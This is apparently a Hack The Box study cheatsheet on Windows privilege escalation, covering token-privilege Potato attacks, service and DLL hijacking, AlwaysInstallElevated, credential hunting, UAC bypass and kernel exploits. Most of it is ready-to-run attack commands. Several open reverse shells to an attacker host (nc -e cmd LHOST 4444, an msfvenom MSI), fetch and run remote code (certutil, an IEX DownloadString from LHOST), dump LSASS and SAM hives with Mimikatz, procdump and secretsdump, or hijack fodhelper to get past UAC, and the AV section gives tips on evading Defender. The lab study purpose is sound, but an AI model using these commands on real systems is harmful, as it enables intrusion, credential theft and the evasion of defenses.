# 06 — Windows Privilege Escalation

Goal: low-privileged Windows shell → `Administrator` / `SYSTEM` and read the flags. Start with `whoami /priv` — token privileges decide half of all Windows HTB privesc paths.

---

## 1. First 60 Seconds

```cmd
whoami
whoami /priv
whoami /groups
whoami /all
hostname
systeminfo
ipconfig /all
net user
net localgroup administrators
netstat -ano
tasklist /svc
set
type C:\Users\%USERNAME%\Desktop\user.txt
```

```powershell
Get-ChildItem C:\Users -Recurse -Filter user.txt -ErrorAction SilentlyContinue
Get-ChildItem Env:
Get-CimInstance Win32_OperatingSystem | Select Caption,Version,BuildNumber
Get-CimInstance Win32_Service | Where-Object {$_.PathName -notmatch '^"'} | Select Name,PathName,State,StartMode
Get-LocalGroupMember -Group Administrators
```

Notes:
- **`whoami /priv`** — look for `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`, `SeBackupPrivilege`, `SeRestorePrivilege`, `SeTakeOwnershipPrivilege`, `SeDebugPrivilege`, `SeLoadDriverPrivilege`.
- **`whoami /groups`** — check integrity level (Medium vs High) and whether you are in `Administrators` (UAC may still filter your token).
- **Domain-joined?** `whoami /fqdn`, `systeminfo | findstr /i Domain`, `nltest /dsgetdc:domain` → go to [07-active-directory.md](07-active-directory.md) after local enum.

---

## 2. Automated Enumeration

Serve tools from Kali (`cd ~/tools/windows && serve 8001`). Transfer with [file-transfer.md](../cheatsheets/file-transfer.md).

```cmd
:: winPEAS
certutil -urlcache -split -f http://LHOST:8001/winPEASx64.exe C:\Windows\Temp\wp.exe
C:\Windows\Temp\wp.exe

:: If .NET / console issues, run the "any" build or output to file
C:\Windows\Temp\winPEASany.exe cmd > C:\Windows\Temp\wp-out.txt
type C:\Windows\Temp\wp-out.txt
```

PowerShell:

```powershell
# PowerUp
IEX (New-Object Net.WebClient).DownloadString('http://LHOST:8001/PowerUp.ps1')
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all

# SharpUp
.\SharpUp.exe audit
```

Also useful: `winPEAS.bat` (no .NET), `Sherlock.ps1`, `Watson.exe` (missing patches; note OS build compatibility), `accesschk.exe` (Sysinternals) for service/file ACL checks.

Tool sources:
- PEASS-ng: https://github.com/peass-ng/PEASS-ng/releases/latest (`winPEASx64.exe`, `winPEASany.exe`, `winPEAS.bat`)
- PowerSploit: https://github.com/PowerShellMafia/PowerSploit
- GhostPack binaries: https://github.com/r3motecontrol/Ghostpack-CompiledBinaries (Seatbelt, SharpUp, Rubeus, etc.)
- Sysinternals: https://learn.microsoft.com/sysinternals/ (AccessChk, PsExec, ProcDump, Sigcheck)

---

## 3. Token Privileges (`whoami /priv`)

### SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege — "Potato" attacks

Very common on service accounts (`iis apppool\...`, `networkservice`, `localservice`, MSSQL service accounts).

| Target OS | Tool | Example |
|---|---|---|
| Windows 10 1809+, Server 2019+ | **PrintSpoofer** | `PrintSpoofer.exe -i -c cmd` |
| Most modern Windows, .NET available | **GodPotato** | `GodPotato.exe -cmd "cmd /c whoami"` |
| Old Windows (7/8/2008/2012/2016, Win10 pre-1809) | **JuicyPotato** | `JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c C:\Temp\nc.exe -e cmd LHOST 4444" -t *` (may need CLSID) |
| Modern alternative | **JuicyPotatoNG** / **RoguePotato** / **SweetPotato** | Check tool usage (`-h`) |

Typical flow:

```cmd
:: listener on attacker: rlwrap -cAr nc -lvnp 4444

:: Get a SYSTEM command
C:\Temp\PrintSpoofer.exe -i -c whoami

:: SYSTEM reverse shell via cmd/nc
C:\Temp\PrintSpoofer.exe -c "C:\Temp\nc.exe -e cmd.exe LHOST 4444"

:: GodPotato
C:\Temp\GodPotato.exe -cmd "C:\Temp\nc.exe -e cmd.exe LHOST 4444"
```

Always check `-h` for the exact flags of the tool version you have. If the default CLSID fails on JuicyPotato, use the CLSID for the target OS (e.g., `{4991d34b-80a1-4291-83b6-3328366b9097}` is commonly cited for older builds; look up the correct one).

### SeBackupPrivilege / SeRestorePrivilege

Can read/write files bypassing ACLs — dump the SAM/SYSTEM hives for local hashes, or copy `NTDS.dit` on a DC.

```cmd
reg save hklm\sam C:\Temp\sam
reg save hklm\system C:\Temp\system
reg save hklm\security C:\Temp\security
```

(If `reg save` is denied, use `robocopy /b C:\Windows\System32\config C:\Temp sam system security` or `esentutl` / `diskshadow` for NTDS.)

Exfiltrate then on Kali:

```bash
impacket-secretsdump -sam sam -system system -security security LOCAL
```

### SeTakeOwnershipPrivilege

Take ownership of any file, then grant yourself access:

```cmd
takeown /f C:\path\file
icacls C:\path\file /grant %USERNAME%:F
```

### SeDebugPrivilege

Dump LSASS memory (local admin context on older Windows, or when debug privilege is enabled):

```cmd
procdump.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp
```

On Kali (or Windows) with Mimikatz:

```
mimikatz # sekurlsa::minidump C:\Temp\lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Mimikatz can also be run directly if the token allows:

```cmd
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

### SeLoadDriverPrivilege

Load a signed vulnerable driver to disable protections / escalate (advanced). Look at `EopLoadDriver` / `Capcom.sys` techniques; only when simpler paths fail.

---

## 4. Services

### Unquoted service paths

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```

PowerShell:

```powershell
Get-CimInstance Win32_Service | Where-Object {$_.PathName -notmatch '^"' -and $_.PathName -match ' '} |
  Select-Object Name,PathName,State,StartMode | Format-List
```

If the path contains a space and is unquoted, Windows tries each possible binary name in order, e.g. for `C:\Program Files\Vuln App\service.exe` it tries `C:\Program.exe`, `C:\Program Files\Vuln.exe`, ... Check write permissions on those directories with `icacls`:

```cmd
icacls "C:\Program Files\Vuln App"
icacls "C:\"
accesschk.exe /accepteula -uwdq "C:\Program Files\Vuln App"
```

If writable: place `Vuln.exe` (or `Program.exe`) — a reverse shell binary or a command that adds you to Administrators — then restart the service (if you have permission: `sc stop <svc> & sc start <svc>` or `net stop/start`, or wait for reboot).

### Weak service binary / config permissions

```cmd
sc qc <service>
icacls "C:\path\to\service.exe"
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
accesschk.exe /accepteula -uwcqv "Everyone" *
accesschk.exe /accepteula -uwcqv "%USERNAME%" *
```

- If the **service binary** is writable by your user: replace it (after backing up) with a reverse shell exe, restart the service.
- If the service **configuration** is writable (`SERVICE_CHANGE_CONFIG`): point `binPath` to your payload and restart:

```cmd
sc config <svc> binPath= "C:\Temp\shell.exe"
sc stop <svc>
sc start <svc>
```

- `PowerUp`: `Get-ModifiableService`, `Get-ModifiableServiceFile`, `Invoke-ServiceAbuse -Name <svc> -Command ...`.

### Service DLL hijacking

If a service loads a DLL from a missing/writable location, place a malicious DLL with the expected name in that directory. Look at `winPEAS` DLL hijack results, `PowerUp`'s `Find-PathDLLHijack`/`Get-ModifiablePath`, or use Process Monitor on a lab VM. A minimal DLL that runs `cmd.exe` via `DllMain` is enough. Restart the service.

---

## 5. Scheduled Tasks, Autoruns & Registry

```cmd
schtasks /query /fo LIST /v
schtasks /query /tn "TaskName" /fo LIST /v
```

PowerShell:

```powershell
Get-ScheduledTask | ForEach-Object {
  $a = $_.Actions | Select-Object Execute,Arguments
  [pscustomobject]@{Name=$_.TaskName; Path=$_.TaskPath; State=$_.State; Action=($a.Execute -join ' ') + ' ' + ($a.Arguments -join ' ')}
} | Format-Table -AutoSize -Wrap
```

Check permissions of task scripts/binaries (`icacls`). If writable, replace with payload and wait for (or trigger) the task. Tasks running as `SYSTEM`/`Administrator` are the juiciest.

Run keys / startup:

```cmd
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run
```

Check referenced binaries for weak permissions (PowerUp `Get-ModifiableRegistryAutoRun`).

---

## 6. AlwaysInstallElevated

Both registry keys must be `0x1`:

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

If both are set to `1`:

```bash
# attacker
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f msi -o web/shell.msi
```

```cmd
:: on target (listener running)
msiexec /quiet /qn /i C:\Temp\shell.msi
```

Or add an admin user via PowerUp: `Write-UserAddMSI` → produces `UserAdd.msi` → run it.

---

## 7. Credential Hunting

```cmd
:: Saved credentials
cmdkey /list
runas /savecred /user:Administrator cmd.exe     :: if a saved credential exists

:: Search files for secrets
findstr /si password *.txt *.ini *.config *.xml *.yaml *.yml *.json *.ps1 *.bat *.cmd
dir /s /b *pass* *cred* *vnc* *.kdbx *.config *.ini *.txt *.xml 2>nul

:: PowerShell history
type C:\Users\%USERNAME%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
dir /s /b C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

:: Unattend / sysprep files
dir /s /b C:\Windows\Panther\Unattend.xml C:\Windows\Panther\unattend.xml C:\Windows\Panther\Unattended.xml C:\Windows\System32\Sysprep\sysprep.xml C:\Windows\System32\Sysprep\sysprep.inf 2>nul

:: IIS config
type C:\Windows\System32\inetsrv\config\applicationHost.config
type C:\inetpub\wwwroot\web.config

:: Registry search (slow but useful)
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

:: PuTTY saved sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
:: FileZilla
type C:\Users\%USERNAME%\AppData\Roaming\FileZilla\recentservers.xml
type "C:\Program Files\FileZilla Server\FileZilla Server.xml"
:: VNC
reg query HKCU\Software\TightVNC\Server
reg query HKCU\Software\RealVNC\WinVNC4
:: Winlogon default password
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

Other places:
- `C:\Windows\System32\config\SAM` / `SYSTEM` / `SECURITY` (if readable or via SeBackupPrivilege).
- `C:\Windows\REP`? no; `C:\Windows\Panther\*`, `C:\Users\*\Desktop`, `Documents`, `Downloads`, `C:\Temp`, `C:\Backup`, `C:\inetpub\wwwroot`, `C:\xampp`, `C:\ProgramData`.
- Web app configs (`.env`, `web.config`) with DB or service-account passwords.
- Scheduled task PowerShell scripts with embedded credentials.
- Password in environment variables (`set`, `Get-ChildItem Env:`), service account descriptions (`net user <user> /domain`? `Get-WmiObject Win32_UserAccount`? descriptions can hold passwords: `Get-LocalUser | Select Name,Description`; `Get-ADUser -Filter * -Properties Description`).

Cracking local hashes:

```bash
impacket-secretsdump -sam sam -system system -security security LOCAL
hashcat -m 1000 ntlm-hashes.txt /usr/share/wordlists/rockyou.txt
# or Pass-the-Hash directly:
evil-winrm -i $TARGET -u Administrator -H <NTHASH>
impacket-psexec Administrator@$TARGET -hashes :<NTHASH>
```

---

## 8. UAC & Admin-but-Medium Integrity

Check: `whoami /groups | findstr /i "S-1-16"` (Medium = 8192, High = 12288). If you are in `Administrators` but at Medium integrity, UAC is filtering your token.

- Easiest: get a High integrity shell through a service (PsExec as SYSTEM via an admin-only path) or use a UAC bypass tool (e.g., `UACME` — akagi/UACME on GitHub, `akagi64.exe <method> <command>`).
- `fodhelper.exe` registry bypass (auto-elevates):

```cmd
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /ve /d "C:\Temp\shell.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /d "" /f
fodhelper.exe
reg delete HKCU\Software\Classes\ms-settings /f
```

(Use only when needed; a High-integrity admin shell is usually available more simply on HTB.)

---

## 9. Privileged Processes, Sessions & Misc

- **Writable `C:\Program Files` / service directories** → replace executable or DLL loaded by a SYSTEM service/process.
- **Root/system process running from a writable location** → overwrite its binary and restart/let it run.
- **`C:\Windows\Temp` / `C:\ProgramData`** writable scripts picked up by SYSTEM tasks.
- **Installed software**: check `C:\Program Files`, `C:\Program Files (x86)`, `Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*` for outdated apps (e.g., old versions with local privesc CVEs).
- **`AlwaysInstallElevated`**, **`Regsvr32`**, **`.hta`**? Not privesc by themselves; focus on misconfigs above.
- **Logs**: `C:\Windows\Temp\*.log`, app logs often contain passwords/tokens.
- **Backup files**: `*.zip`, `*.bak`, `*.old`, `.config` backups, `web.config.bak`.
- **Clipboard / RDP sessions**: if you have admin access, `query user`, and consider `tscon`/session hijack; as low-priv, skip.

---

## 10. Kernel & Patch-Level Exploits

```cmd
systeminfo
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

Exfil `systeminfo` output to Kali and run Windows Exploit Suggester Next Generation:

```bash
git clone https://github.com/bitsadmin/wesng ~/tools/wesng
python3 ~/tools/wesng/wes.py systeminfo.txt
python3 ~/tools/wesng/wes.py systeminfo.txt -i "Elevation of Privilege"
```

Or use `Watson.exe` / `Sherlock.ps1` on the target (note .NET/OS compatibility).

Famous local privilege escalation bugs to recognize:

| CVE / Name | Target | Notes |
|---|---|---|
| MS17-010 EternalBlue | Old SMBv1 Windows (7/2008/2012) | Remote SMB exploit; check `nmap --script smb-vuln-ms17-010` |
| CVE-2021-34527 PrintNightmare | Print Spooler service | Print spooler + vulnerable patch level; local/remote; `searchsploit printnightmare` |
| CVE-2021-36934 SeriousSAM / HiveNightmare | Win10/11 (2021) | Read SAM/SYSTEM via `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy*` |
| CVE-2020-0796 SMBGhost | Win10 1903/1909 | SMBv3 compression; remote; older builds |
| CVE-2019-1388 | Certificate dialog on older Windows | UAC elevation via hhcert; less common |
| CVE-2022-24521 / CLFS / etc. | Patch-dependent | Use wesng results and verify |

Only use kernel exploits after checking config-based paths — they can crash the box.

---

## 11. Antivirus / Defender Notes

Check:

```powershell
Get-MpComputerStatus
Get-MpPreference | Select-Object ExclusionPath,ExclusionProcess
```

- Public tools (`winPEAS`, Mimikatz, `nc.exe`) are heavily signatured. Prefer PowerShell in-memory (`IEX (New-Object Net.WebClient).DownloadString(...)`), .NET reflection/`Add-Type`, or custom-compiled binaries.
- If Defender real-time is off or exclusions exist, use the tool normally.
- Don't disable Defender unless you already have admin/SYSTEM privileges — and on HTB, check whether it's even enforced.
- Obfuscation/encoding may not be enough if AMSI is active; hunt for credentials and misconfigurations manually if tools get quarantined.

---

## 12. Domain-Joined Machine?

Once you have local privesc or any domain credentials:

1. Collect BloodHound from the host (or from Kali with the creds):
   ```powershell
   .\SharpHound.exe -c All --zipfilename loot.zip
   ```
2. Look for cached domain credentials / LSA secrets:
   ```cmd
   cmdkey /list
   ```
   With admin/SYSTEM: Mimikatz `sekurlsa::logonpasswords`, `lsadump::secrets`, `lsadump::cache`.
3. Pivot to [07-active-directory.md](07-active-directory.md).

---

## 13. Windows Privesc Checklist

- [ ] `whoami /all` — privileges, groups, integrity level, domain
- [ ] `systeminfo`, `ipconfig /all`, `net user`, `net localgroup administrators`
- [ ] `winPEAS` / `PowerUp` `Invoke-AllChecks` / `Seatbelt`
- [ ] Token privileges: SeImpersonate → PrintSpoofer/GodPotato/JuicyPotato; SeBackup → hive dump; SeTakeOwnership; SeDebug
- [ ] Unquoted service paths + writable service binaries/configs
- [ ] Scheduled tasks, autorun registry keys, startup folders
- [ ] AlwaysInstallElevated
- [ ] Credentials: cmdkey, PowerShell history, unattend/sysprep, IIS config, PuTTY/FileZilla/VNC, configs, registry
- [ ] User is admin but Medium integrity? UAC bypass
- [ ] `systeminfo` → `wes.py` / Watson / Sherlock
- [ ] AV status and tool compatibility
- [ ] Exfiltrate flags, save proof, document timeline

Next: [07-active-directory.md](07-active-directory.md)
